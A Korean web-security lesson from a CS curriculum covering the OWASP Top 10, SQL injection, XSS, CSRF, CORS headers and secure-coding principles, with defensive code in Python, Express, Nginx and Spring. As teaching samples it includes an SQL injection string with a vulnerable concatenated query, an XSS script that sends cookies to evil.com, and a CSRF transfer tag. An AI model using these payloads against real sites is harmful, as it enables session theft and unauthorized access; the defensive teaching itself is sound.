# Day 68 - 보안: OWASP Top 10, CORS, 시큐어 코딩

> 71일 CS 커리큘럼 | Day 68 | 분야: 웹 보안(Web Security)

---

## 1. 핵심 질문

> **Prepared Statement가 SQL Injection을 막는 원리는 무엇인가?**

이 질문에 대한 답변은 문서 마지막 섹션에서 상세히 다룬다.

---

## 2. 개념 설명

### 2.1 OWASP Top 10 주요 항목

OWASP(Open Web Application Security Project)는 웹 애플리케이션의 가장 치명적인 보안 위협을 정리한 목록이다.

| 순위 | 항목 | 설명 |
|------|------|------|
| A01 | **Broken Access Control** | 권한 없는 리소스에 접근, 권한 상승 |
| A02 | **Cryptographic Failures** | 민감 데이터 노출, 약한 암호화 |
| A03 | **Injection** | SQL, NoSQL, OS 명령어, LDAP 인젝션 |
| A04 | **Insecure Design** | 설계 단계의 보안 결함 |
| A05 | **Security Misconfiguration** | 불필요한 기능 활성화, 기본 설정 사용 |
| A06 | **Vulnerable Components** | 알려진 취약점이 있는 라이브러리 사용 |
| A07 | **Auth Failures** | 인증/세션 관리 결함 |
| A08 | **Software & Data Integrity** | CI/CD 파이프라인, 업데이트 무결성 미검증 |
| A09 | **Logging & Monitoring Failures** | 불충분한 로깅, 모니터링 부재 |
| A10 | **SSRF** | 서버가 공격자 지정 URL로 요청 |

```
┌─────────────────────────────────────────────────────────┐
│                OWASP Top 10 위협 관계도                   │
├─────────────────────────────────────────────────────────┤
│                                                         │
│   [접근 제어]                                             │
│       └──→ Broken Access Control (A01) ──→ 권한 상승     │
│                                                         │
│   [데이터 보호]                                           │
│       └──→ Cryptographic Failures (A02) ──→ 데이터 노출  │
│                                                         │
│   [사용자 입력]                                           │
│       └──→ Injection (A03) ──→ DB/OS 침투                │
│                                                         │
│   [설계/구성]                                             │
│       ├──→ Insecure Design (A04) ──→ 구조적 결함         │
│       ├──→ Security Misconfiguration (A05) ──→ 설정 노출 │
│       └──→ Vulnerable Components (A06) ──→ 공급망 공격   │
│                                                         │
│   [인증/무결성]                                           │
│       ├──→ Auth Failures (A07) ──→ 계정 탈취             │
│       └──→ Software & Data Integrity (A08) ──→ 변조      │
│                                                         │
│   [운영/서버]                                             │
│       ├──→ Logging & Monitoring Failures (A09) ──→ 탐지 실패│
│       └──→ SSRF (A10) ──→ 내부망 접근                    │
│                                                         │
└─────────────────────────────────────────────────────────┘
```

---

### 2.2 SQL Injection

#### 공격 원리

사용자 입력이 SQL 쿼리에 직접 삽입되어 쿼리의 구조 자체를 변조하는 공격이다.

```
┌──────────────────────────────────────────────────────┐
│                SQL Injection 공격 흐름                 │
├──────────────────────────────────────────────────────┤
│                                                      │
│  [공격자] ──→ 입력: ' OR '1'='1' --                   │
│      │                                               │
│      ▼                                               │
│  [웹 서버] ──→ 문자열 결합으로 쿼리 생성                 │
│      │                                               │
│      ▼                                               │
│  SELECT * FROM users                                 │
│  WHERE id='' OR '1'='1' --' AND pw='...'             │
│      │                                               │
│      ▼                                               │
│  [DB] ──→ 전체 사용자 데이터 반환 (인증 우회)            │
│                                                      │
└──────────────────────────────────────────────────────┘
```

#### 방어: Prepared Statement

SQL 쿼리의 **구조(템플릿)**와 **데이터(파라미터)**를 분리하여 처리한다.

```
┌──────────────────────────────────────────────────────┐
│           Prepared Statement 처리 과정                 │
├──────────────────────────────────────────────────────┤
│                                                      │
│  1단계: 파싱(Parse)                                   │
│     SQL 템플릿: SELECT * FROM users WHERE id=?        │
│     → 구문 분석 → 실행 계획 생성 (구조 확정)             │
│                                                      │
│  2단계: 바인딩(Bind)                                   │
│     파라미터: "' OR '1'='1"                            │
│     → 순수 "문자열 데이터"로만 취급                      │
│     → 쿼리 구조 변경 불가                               │
│                                                      │
│  3단계: 실행(Execute)                                  │
│     WHERE id = "' OR '1'='1'"  ← 리터럴 문자열 비교    │
│     → 매칭 결과 없음 → 공격 실패                        │
│                                                      │
└──────────────────────────────────────────────────────┘
```

#### ORM 보호

ORM(Object-Relational Mapping)은 내부적으로 Prepared Statement를 사용하여 SQL Injection을 방지한다. 단, **raw query** 사용 시에는 여전히 취약할 수 있다.

---

### 2.3 XSS (Cross-Site Scripting)

#### 유형 비교

| 유형 | 저장 위치 | 실행 시점 | 위험도 |
|------|----------|----------|--------|
| **Stored XSS** | 서버 DB에 저장 | 페이지 로드 시 | 높음 |
| **Reflected XSS** | URL 파라미터 | 링크 클릭 시 | 중간 |
| **DOM-based XSS** | 클라이언트 DOM | JS 실행 시 | 중간 |

```
┌──────────────────────────────────────────────────┐
│              Stored XSS 공격 흐름                  │
├──────────────────────────────────────────────────┤
│                                                  │
│  [공격자] ──→ 게시글에 <script> 삽입               │
│      │                                           │
│      ▼                                           │
│  [서버 DB] ──→ 악성 스크립트 저장                   │
│      │                                           │
│      ▼                                           │
│  [피해자] ──→ 게시글 열람                           │
│      │                                           │
│      ▼                                           │
│  [브라우저] ──→ 스크립트 실행 → 쿠키 탈취            │
│                                                  │
└──────────────────────────────────────────────────┘
```

#### 방어 기법

| 방어 기법 | 설명 |
|----------|------|
| **CSP (Content Security Policy)** | 허용된 출처의 스크립트만 실행하도록 브라우저에 지시 |
| **출력 이스케이핑** | `<`, `>`, `&`, `"` 등을 HTML 엔티티로 변환 |
| **HttpOnly 쿠키** | JavaScript에서 쿠키 접근 차단 → 쿠키 탈취 방지 |
| **X-XSS-Protection** | 브라우저 내장 XSS 필터 활성화 (레거시) |

---

### 2.4 CSRF (Cross-Site Request Forgery)

#### 공격 원리

```
┌──────────────────────────────────────────────────────┐
│                CSRF 공격 흐름                          │
├──────────────────────────────────────────────────────┤
│                                                      │
│  1. [피해자] ──→ bank.com 로그인 (세션 쿠키 보유)       │
│                                                      │
│  2. [공격자] ──→ evil.com에 악성 폼 삽입                │
│     <img src="bank.com/transfer?to=attacker&amt=100"> │
│                                                      │
│  3. [피해자] ──→ evil.com 방문                         │
│     → 브라우저가 bank.com 쿠키를 자동 첨부하여 요청      │
│                                                      │
│  4. [bank.com] ──→ 정상 요청으로 판단 → 송금 실행       │
│                                                      │
└──────────────────────────────────────────────────────┘
```

#### 방어 기법

| 방어 기법 | 원리 |
|----------|------|
| **CSRF Token** | 서버가 발급한 랜덤 토큰을 폼에 포함, 요청 시 검증 |
| **SameSite Cookie** | 쿠키의 `SameSite` 속성으로 크로스 사이트 요청 시 쿠키 전송 차단 |
| **Referer 검증** | 요청의 출처(Referer 헤더)가 자사 도메인인지 확인 |

```
SameSite 속성 비교:

Strict : 크로스 사이트 요청 시 쿠키 전송 안 함 (가장 안전)
Lax    : GET 네비게이션만 쿠키 전송 허용 (기본값)
None   : 모든 요청에 쿠키 전송 (Secure 필수)
```

---

### 2.5 CORS (Cross-Origin Resource Sharing)

#### 왜 존재하는가?

브라우저의 **동일 출처 정책(Same-Origin Policy)**은 다른 출처의 리소스 접근을 차단한다. CORS는 이 제한을 **안전하게 완화**하기 위한 HTTP 헤더 기반 메커니즘이다.

```
출처(Origin) = 프로토콜 + 호스트 + 포트

https://api.example.com:443
  │          │            │
  프로토콜    호스트        포트

→ 셋 중 하나라도 다르면 "다른 출처(Cross-Origin)"
```

#### 동작 원리

**Simple Request (단순 요청)**

조건: GET/HEAD/POST + 단순 헤더 + 단순 Content-Type

```
[브라우저]                          [서버]
    │                                │
    │── GET /data ──────────────────→│
    │   Origin: https://app.com      │
    │                                │
    │←── 200 OK ─────────────────────│
    │   Access-Control-Allow-Origin: │
    │   https://app.com              │
    │                                │
```

**Preflight Request (사전 요청)**

조건: PUT/DELETE, 커스텀 헤더, application/json 등

```
[브라우저]                          [서버]
    │                                │
    │── OPTIONS /data ──────────────→│  ← 사전 요청
    │   Origin: https://app.com      │
    │   Access-Control-Request-      │
    │     Method: PUT                │
    │   Access-Control-Request-      │
    │     Headers: Content-Type      │
    │                                │
    │←── 204 No Content ─────────────│  ← 허용 응답
    │   Access-Control-Allow-Origin: │
    │     https://app.com            │
    │   Access-Control-Allow-        │
    │     Methods: PUT, POST         │
    │   Access-Control-Max-Age: 3600 │
    │                                │
    │── PUT /data ──────────────────→│  ← 실제 요청
    │   Origin: https://app.com      │
    │                                │
    │←── 200 OK ─────────────────────│
    │                                │
```

#### 주요 CORS 헤더

| 헤더 | 설명 |
|------|------|
| `Access-Control-Allow-Origin` | 허용할 출처 (`*` 또는 특정 도메인) |
| `Access-Control-Allow-Methods` | 허용할 HTTP 메서드 |
| `Access-Control-Allow-Headers` | 허용할 요청 헤더 |
| `Access-Control-Allow-Credentials` | 쿠키/인증 정보 포함 허용 여부 |
| `Access-Control-Max-Age` | Preflight 결과 캐시 시간(초) |

> ⚠️ `Allow-Origin: *`와 `Allow-Credentials: true`는 동시 사용 불가. 쿠키를 보내려면 반드시 특정 출처를 명시해야 한다.

---

### 2.6 시큐어 코딩 원칙

| 원칙 | 설명 |
|------|------|
| **입력 검증 (Input Validation)** | 모든 외부 입력을 화이트리스트 기반으로 검증 |
| **출력 인코딩 (Output Encoding)** | 출력 컨텍스트(HTML, JS, URL)에 맞게 인코딩 |
| **최소 권한 원칙 (Least Privilege)** | 필요한 최소한의 권한만 부여 |
| **심층 방어 (Defense in Depth)** | 여러 계층에서 보안 적용 |
| **안전한 기본값 (Secure Defaults)** | 기본 설정이 안전하도록 구성 |

---

## 3. 예시 코드

### 3.1 SQL Injection 공격 / 방어

**❌ 취약한 코드 (문자열 결합)**

```python
# 공격자 입력: username = "' OR '1'='1' --"
query = f"SELECT * FROM users WHERE name='{username}' AND pw='{password}'"
cursor.execute(query)
# 실행되는 쿼리: SELECT * FROM users WHERE name='' OR '1'='1' --' AND pw='...'
# → 전체 사용자 반환 (인증 우회)
```

**✅ 안전한 코드 (Prepared Statement)**

```python
query = "SELECT * FROM users WHERE name=%s AND pw=%s"
cursor.execute(query, (username, password))
# username에 어떤 값이 들어와도 순수 문자열로 처리
```

**✅ ORM 사용 (SQLAlchemy)**

```python
user = session.query(User).filter(User.name == username, User.pw == password).first()
# 내부적으로 Prepared Statement 사용
```

---

### 3.2 XSS 공격 / 방어

**❌ Stored XSS 공격**

```html
<!-- 공격자가 게시글에 입력 -->
<script>fetch('https://evil.com/steal?cookie='+document.cookie)</script>
```

**✅ 출력 이스케이핑 방어**

```python
from markupsafe import escape

safe_output = escape(user_input)
# <script> → &lt;script&gt; (실행 불가)
```

**✅ CSP 헤더 설정**

```
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self'
```

**✅ HttpOnly 쿠키 설정**

```python
response.set_cookie('session_id', value=token, httponly=True, secure=True, samesite='Lax')
```

---

### 3.3 CSRF 방어

**✅ CSRF Token (Flask 예시)**

```html
<form method="POST" action="/transfer">
    <input type="hidden" name="csrf_token" value="{{ csrf_token() }}">
    <input type="text" name="amount">
    <button type="submit">송금</button>
</form>
```

---

### 3.4 CORS 설정 예제

**Express.js**

```javascript
const cors = require('cors');
app.use(cors({
  origin: 'https://app.example.com',
  methods: ['GET', 'POST', 'PUT'],
  credentials: true
}));
```

**Nginx**

```nginx
location /api/ {
    add_header Access-Control-Allow-Origin "https://app.example.com";
    add_header Access-Control-Allow-Methods "GET, POST, PUT";
    add_header Access-Control-Allow-Credentials "true";

    if ($request_method = OPTIONS) {
        add_header Access-Control-Max-Age 3600;
        return 204;
    }
}
```

**Spring Boot**

```java
@Configuration
public class CorsConfig implements WebMvcConfigurer {
    @Override
    public void addCorsMappings(CorsRegistry registry) {
        registry.addMapping("/api/**")
                .allowedOrigins("https://app.example.com")
                .allowedMethods("GET", "POST", "PUT")
                .allowCredentials(true);
    }
}
```

---

## 4. CS 활용

### 4.1 보안 감사 (Security Audit)

```
┌─────────────────────────────────────────────────┐
│              보안 감사 프로세스                     │
├─────────────────────────────────────────────────┤
│                                                 │
│  코드 리뷰 ──→ 정적 분석(SAST) ──→ 동적 분석(DAST) │
│      │              │                  │        │
│      ▼              ▼                  ▼        │
│  수동 검토     SonarQube          OWASP ZAP      │
│  (로직 결함)   (코드 취약점)      (런타임 취약점)   │
│                                                 │
└─────────────────────────────────────────────────┘
```

### 4.2 DevSecOps 파이프라인

```
┌──────────────────────────────────────────────────────┐
│               DevSecOps CI/CD 파이프라인               │
├──────────────────────────────────────────────────────┤
│                                                      │
│  Code → Build → SAST → Test → DAST → Deploy → Monitor│
│           │       │             │              │      │
│           ▼       ▼             ▼              ▼      │
│        의존성   코드 취약점    런타임 취약점   WAF/IDS  │
│        검사     스캔          스캔            모니터링  │
│     (Snyk)  (SonarQube)   (ZAP)         (CloudWatch) │
│                                                      │
└──────────────────────────────────────────────────────┘
```

### 4.3 보안 테스트 자동화

| 도구 | 유형 | 용도 |
|------|------|------|
| **SonarQube** | SAST | 소스 코드 정적 분석 |
| **OWASP ZAP** | DAST | 실행 중인 앱 동적 분석 |
| **Snyk** | SCA | 오픈소스 의존성 취약점 검사 |
| **Trivy** | 컨테이너 | Docker 이미지 취약점 스캔 |
| **Burp Suite** | 수동/자동 | 웹 앱 침투 테스트 |

---

## 5. 면접 질문 & 답변

### Q1. XSS와 CSRF의 차이점은?

**A:**

| 구분 | XSS | CSRF |
|------|-----|------|
| 공격 대상 | 사용자의 **브라우저** | 사용자의 **인증된 세션** |
| 공격 방식 | 악성 스크립트를 **주입하여 실행** | 인증된 사용자의 권한으로 **요청을 위조** |
| 신뢰 악용 | 사용자가 **사이트를 신뢰**하는 것을 악용 | 서버가 **사용자를 신뢰**하는 것을 악용 |
| 방어 | CSP, 이스케이핑, HttpOnly | CSRF Token, SameSite Cookie |

XSS는 "사이트 안에서 악성 코드를 실행"하는 것이고, CSRF는 "사이트 밖에서 사용자 행세를 하는 것"이다.

---

### Q2. CORS의 Preflight 요청은 왜 필요한가?

**A:**

Preflight(사전 요청)은 **실제 요청을 보내기 전에** 서버가 해당 크로스 오리진 요청을 허용하는지 확인하는 안전장치이다.

필요한 이유:
1. **부작용 방지**: PUT, DELETE 같은 요청은 서버 상태를 변경할 수 있으므로, 허용 여부를 먼저 확인해야 한다.
2. **하위 호환성**: CORS 이전에 만들어진 서버는 크로스 오리진 요청을 예상하지 못하므로, 사전 확인 없이 요청을 보내면 의도치 않은 동작이 발생할 수 있다.
3. **서버 보호**: 서버가 명시적으로 허용하지 않은 메서드나 헤더를 사용하는 요청을 차단한다.

브라우저가 OPTIONS 메서드로 사전 요청을 보내고, 서버의 응답 헤더(`Access-Control-Allow-*`)를 확인한 후에만 실제 요청을 전송한다.

---

### Q3. 시큐어 코딩에서 "입력 검증"과 "출력 인코딩"을 모두 해야 하는 이유는?

**A:**

**입력 검증**은 잘못된 데이터가 시스템에 들어오는 것을 막는 **1차 방어선**이고, **출력 인코딩**은 데이터가 다른 컨텍스트에서 해석될 때 악용되지 않도록 하는 **2차 방어선**이다.

둘 다 필요한 이유:
- 입력 검증만으로는 모든 공격 벡터를 차단할 수 없다 (우회 기법 존재)
- 같은 데이터라도 HTML, JavaScript, SQL 등 **출력 컨텍스트에 따라 위험도가 다르다**
- 심층 방어(Defense in Depth) 원칙에 따라 여러 계층에서 보안을 적용해야 한다

예: 사용자 이름에 `<script>`를 입력 검증으로 차단하더라도, DB에 이미 저장된 레거시 데이터가 있을 수 있으므로 출력 시에도 반드시 이스케이핑해야 한다.

---

## 6. 핵심 질문 답변

### Prepared Statement가 SQL Injection을 막는 원리

Prepared Statement는 SQL 쿼리 처리를 **"파싱(구조 확정)"**과 **"바인딩(데이터 주입)"** 두 단계로 분리함으로써 SQL Injection을 원천 차단한다.

#### 일반 쿼리 (취약)

```
사용자 입력: ' OR '1'='1' --

1. 문자열 결합:
   "SELECT * FROM users WHERE id='" + input + "'"

2. DB에 전달:
   SELECT * FROM users WHERE id='' OR '1'='1' --'
                              ↑
                    입력이 쿼리 구조를 변경함

3. 파싱: 변조된 구조로 실행 계획 생성
4. 실행: 전체 행 반환 → 공격 성공
```

#### Prepared Statement (안전)

```
1. 준비(Prepare) 단계:
   SQL 템플릿: SELECT * FROM users WHERE id = ?
   → DB가 구문 분석(파싱) 수행
   → 실행 계획 생성
   → 쿼리 구조가 이 시점에 "확정"됨 (불변)

2. 바인딩(Bind) 단계:
   파라미터: "' OR '1'='1' --"
   → ? 자리에 값을 바인딩
   → 이 값은 절대로 SQL 구문으로 해석되지 않음
   → 순수한 "문자열 리터럴"로만 취급

3. 실행(Execute) 단계:
   WHERE id = "' OR '1'='1' --"  ← 통째로 하나의 문자열
   → 해당 id를 가진 행 없음 → 공격 실패
```

#### 핵심 원리 요약

```
┌──────────────────────────────────────────────────────┐
│                                                      │
│   일반 쿼리:   코드 + 데이터 → 혼합 → 파싱 → 실행     │
│                         ↑                            │
│                   데이터가 코드로 해석될 수 있음         │
│                                                      │
│   Prepared:    코드 → 파싱 → 구조 확정 → 데이터 바인딩  │
│                                  ↑                   │
│                         구조 확정 후 데이터 주입         │
│                         → 데이터는 절대 코드가 될 수 없음│
│                                                      │
└──────────────────────────────────────────────────────┘
```

핵심은 **"파싱과 바인딩의 시간적 분리"**이다. 쿼리 구조가 먼저 확정된 후에 데이터가 주입되므로, 어떤 악의적 입력이 들어와도 쿼리의 논리적 구조를 변경할 수 없다. 이것이 Prepared Statement가 SQL Injection을 **원천적으로** 방어하는 이유이다.

---

> 📌 Day 68 핵심 정리: 웹 보안의 기본은 **"신뢰할 수 없는 입력은 항상 검증하고, 출력은 항상 인코딩하라"**이다. OWASP Top 10을 숙지하고, CORS를 올바르게 설정하며, Prepared Statement와 같은 안전한 API를 사용하는 것이 시큐어 코딩의 출발점이다.
